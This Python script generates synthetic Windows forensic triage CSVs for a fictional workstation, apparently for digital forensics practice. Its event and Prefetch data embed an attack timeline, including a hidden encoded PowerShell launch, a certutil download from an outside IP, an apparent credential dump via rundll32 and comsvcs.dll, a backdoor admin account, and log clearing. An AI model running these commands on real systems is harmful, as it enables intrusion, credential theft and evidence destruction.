"""Generate synthetic triage CSVs in the column layout of Eric Zimmerman's tools
(PECmd, AmcacheParser, EvtxECmd), for host WS-FIN-07 in the portfolio's shared scenario.

Synthetic lab data only: no real host was collected. Fixed content, deterministic output.
    python scripts/generate_artifacts.py      # rewrites data/WS-FIN-07/*.csv
"""
from __future__ import annotations

import csv
from pathlib import Path

OUT = Path(__file__).resolve().parents[1] / "data" / "WS-FIN-07"

PREFETCH_COLS = ["SourceFilename", "SourceCreated", "SourceModified", "ExecutableName", "Hash", "Size", "Version",
                 "RunCount", "LastRun", "PreviousRun0", "PreviousRun1", "Volume0Name", "Directories", "FilesLoaded"]
AMCACHE_COLS = ["ProgramName", "FileKeyLastWriteTimestamp", "SHA1", "IsOsComponent", "FullPath", "Name",
                "FileExtension", "LinkDate", "ProductName", "Size", "Version", "ProductVersion", "BinaryType",
                "IsPeFile", "Description"]
EVTX_COLS = ["RecordNumber", "TimeCreated", "EventId", "Level", "Provider", "Channel", "Computer", "UserId",
             "MapDescription", "UserName", "RemoteHost", "PayloadData1", "PayloadData2", "ExecutableInfo"]

PF = r"C:\Windows\Prefetch"


def pf(name, h, runs, last, prev0="", prev1="", files="", dirs=""):
    return {"SourceFilename": rf"{PF}\{name}-{h}.pf", "SourceCreated": last, "SourceModified": last,
            "ExecutableName": name, "Hash": h, "Size": "", "Version": "Windows 10 or Windows Server 2016",
            "RunCount": runs, "LastRun": last, "PreviousRun0": prev0, "PreviousRun1": prev1,
            "Volume0Name": r"\VOLUME{01d8a1b2c3d4e5f6-12345678}", "Directories": dirs, "FilesLoaded": files}


def main(out: Path = OUT) -> None:
    out.mkdir(parents=True, exist_ok=True)
    prefetch = [
        pf("CHROME.EXE", "A7C9F1D2", 211, "2026-12-03 08:02:11", "2026-12-02 17:40:03", "2026-12-02 13:11:52",
           r"\VOLUME{x}\PROGRAM FILES\GOOGLE\CHROME\APPLICATION\CHROME.EXE"),
        pf("WINWORD.EXE", "2F4B8C11", 87, "2026-12-03 09:13:40", "2026-12-02 15:21:09", "2026-12-01 10:02:44",
           r"\VOLUME{x}\PROGRAM FILES\MICROSOFT OFFICE\ROOT\OFFICE16\WINWORD.EXE"),
        pf("TEAMS.EXE", "5D6E0A33", 140, "2026-12-03 08:05:31", "2026-12-02 08:01:12"),
        pf("POWERSHELL.EXE", "022A1004", 9, "2026-12-03 09:14:06", "2026-11-27 14:02:10", "",
           r"\VOLUME{x}\WINDOWS\SYSTEM32\WINDOWSPOWERSHELL\V1.0\POWERSHELL.EXE"),
        pf("CERTUTIL.EXE", "F3F9B7E1", 1, "2026-12-03 09:16:06", "", "",
           r"\VOLUME{x}\WINDOWS\SYSTEM32\CERTUTIL.EXE, \VOLUME{x}\USERS\PUBLIC\T.ZIP"),
        pf("U.EXE", "8E1D3A90", 1, "2026-12-03 09:18:06", "", "",
           r"\VOLUME{x}\USERS\PUBLIC\U.EXE, \VOLUME{x}\WINDOWS\SYSTEM32\WININET.DLL", r"\VOLUME{x}\USERS\PUBLIC"),
        pf("RUNDLL32.EXE", "1C2D7E44", 3, "2026-12-03 09:22:06", "2026-11-30 11:00:31", "",
           r"\VOLUME{x}\WINDOWS\SYSTEM32\RUNDLL32.EXE, \VOLUME{x}\WINDOWS\SYSTEM32\COMSVCS.DLL, \VOLUME{x}\USERS\PUBLIC\L.DMP"),
        pf("NET.EXE", "DF2A5C70", 2, "2026-12-03 09:25:06", "2026-12-03 09:24:06"),
        pf("VSSADMIN.EXE", "B21C9A55", 1, "2026-12-03 09:40:06", "", "",
           r"\VOLUME{x}\WINDOWS\SYSTEM32\VSSADMIN.EXE, \VOLUME{x}\WINDOWS\SYSTEM32\VSS_PS.DLL"),
        pf("ONEDRIVE.EXE", "7A0C2B19", 64, "2026-12-03 08:01:57", "2026-12-02 08:00:41"),
    ]
    amcache = [
        {"ProgramName": "Unassociated", "FileKeyLastWriteTimestamp": "2026-12-03 09:18:07",
         "SHA1": "9f2c1a7e44b0d3c5e6f7a8b9c0d1e2f3a4b5c6d7", "IsOsComponent": "False",
         "FullPath": r"c:\users\public\u.exe", "Name": "u.exe", "FileExtension": ".exe", "LinkDate": "1992-06-19 22:22:17",
         "ProductName": "", "Size": "73802", "Version": "", "ProductVersion": "", "BinaryType": "pe32_i386",
         "IsPeFile": "True", "Description": ""},
        {"ProgramName": "Google Chrome", "FileKeyLastWriteTimestamp": "2026-11-28 10:12:40",
         "SHA1": "3b1f8a2c9d0e7f6a5b4c3d2e1f0a9b8c7d6e5f40", "IsOsComponent": "False",
         "FullPath": r"c:\program files\google\chrome\application\chrome.exe", "Name": "chrome.exe",
         "FileExtension": ".exe", "LinkDate": "2026-11-20 03:11:05", "ProductName": "google chrome", "Size": "3172376",
         "Version": "131.0.6778.86", "ProductVersion": "131.0.6778.86", "BinaryType": "pe64_amd64", "IsPeFile": "True",
         "Description": "Google Chrome"},
        {"ProgramName": "Microsoft Teams", "FileKeyLastWriteTimestamp": "2026-11-25 09:00:13",
         "SHA1": "5c7d9e1f3a5b7c9d1e3f5a7b9c1d3e5f7a9b1c3d", "IsOsComponent": "False",
         "FullPath": r"c:\users\a.weber\appdata\local\microsoft\teams\current\teams.exe", "Name": "teams.exe",
         "FileExtension": ".exe", "LinkDate": "2026-10-30 18:44:02", "ProductName": "microsoft teams", "Size": "141221672",
         "Version": "1.7.00.13456", "ProductVersion": "1.7.00.13456", "BinaryType": "pe64_amd64", "IsPeFile": "True",
         "Description": "Microsoft Teams"},
        {"ProgramName": "Unassociated", "FileKeyLastWriteTimestamp": "2026-11-29 16:20:51",
         "SHA1": "6d8e0f2a4b6c8d0e2f4a6b8c0d2e4f6a8b0c2d4e", "IsOsComponent": "False",
         "FullPath": r"c:\users\a.weber\downloads\zoominstallerfull.exe", "Name": "zoominstallerfull.exe",
         "FileExtension": ".exe", "LinkDate": "2026-11-12 07:31:00", "ProductName": "zoom", "Size": "98123456",
         "Version": "6.2.11.40450", "ProductVersion": "6.2.11", "BinaryType": "pe32_i386", "IsPeFile": "True",
         "Description": "Zoom Installer"},
        {"ProgramName": "Unassociated", "FileKeyLastWriteTimestamp": "2026-12-03 09:16:20",
         "SHA1": "", "IsOsComponent": "True", "FullPath": r"c:\windows\system32\certutil.exe", "Name": "certutil.exe",
         "FileExtension": ".exe", "LinkDate": "2024-02-11 01:40:11", "ProductName": "microsoft® windows® operating system",
         "Size": "1569792", "Version": "10.0.22621.1", "ProductVersion": "10.0.22621.1", "BinaryType": "pe64_amd64",
         "IsPeFile": "True", "Description": "CertUtil.exe"},
    ]
    evtx = []
    rec = [4120000]

    def ev(t, eid, ch, prov, desc, user="", remote="", p1="", p2="", exe=""):
        rec[0] += 1
        evtx.append({"RecordNumber": rec[0], "TimeCreated": t, "EventId": eid, "Level": "Info", "Provider": prov,
                     "Channel": ch, "Computer": "WS-FIN-07.corp.local", "UserId": "", "MapDescription": desc,
                     "UserName": user, "RemoteHost": remote, "PayloadData1": p1, "PayloadData2": p2,
                     "ExecutableInfo": exe})

    S, SEC = "Security", "Microsoft-Windows-Security-Auditing"
    ev("2026-12-03 07:58:12", 4624, S, SEC, "Successful logon", r"CORP\a.weber", "", "LogonType 2")
    ev("2026-12-03 09:14:06", 4688, S, SEC, "A new process has been created", r"CORP\a.weber", "",
       r"ParentProcess: C:\Program Files\Microsoft Office\root\Office16\WINWORD.EXE", "",
       "powershell.exe -nop -w hidden -enc JABjAD0ATgBlAHcALQBPAGIAagBlAGMAdAA...")
    ev("2026-12-03 09:16:06", 4688, S, SEC, "A new process has been created", r"CORP\a.weber", "",
       r"ParentProcess: C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe", "",
       r"certutil.exe -urlcache -split -f http://198.51.100.200/tools.zip C:\Users\Public\t.zip")
    ev("2026-12-03 09:24:06", 4720, S, SEC, "A user account was created", r"CORP\a.weber", "", "Target: svc_backup2")
    ev("2026-12-03 09:25:06", 4732, S, SEC, "A member was added to a security-enabled local group", r"CORP\a.weber",
       "", "Group: Administrators", "Member: svc_backup2")
    ev("2026-12-03 09:41:30", 1102, S, "Microsoft-Windows-Eventlog", "The audit log was cleared", r"CORP\a.weber")
    ev("2026-12-03 09:41:31", 104, "System", "Microsoft-Windows-Eventlog", "The System log file was cleared",
       r"CORP\a.weber")
    ev("2026-12-03 12:30:02", 4624, S, SEC, "Successful logon", r"CORP\it.admin", "10.0.1.5", "LogonType 3")

    for name, cols, rows in [("prefetch_PECmd_Output.csv", PREFETCH_COLS, prefetch),
                             ("amcache_UnassociatedFileEntries.csv", AMCACHE_COLS, amcache),
                             ("evtx_EvtxECmd_Output.csv", EVTX_COLS, evtx)]:
        with (out / name).open("w", newline="", encoding="utf-8") as fh:
            w = csv.DictWriter(fh, fieldnames=cols, lineterminator="\n")
            w.writeheader()
            w.writerows(rows)
        print(f"{name}: {len(rows)} rows")


if __name__ == "__main__":
    main()
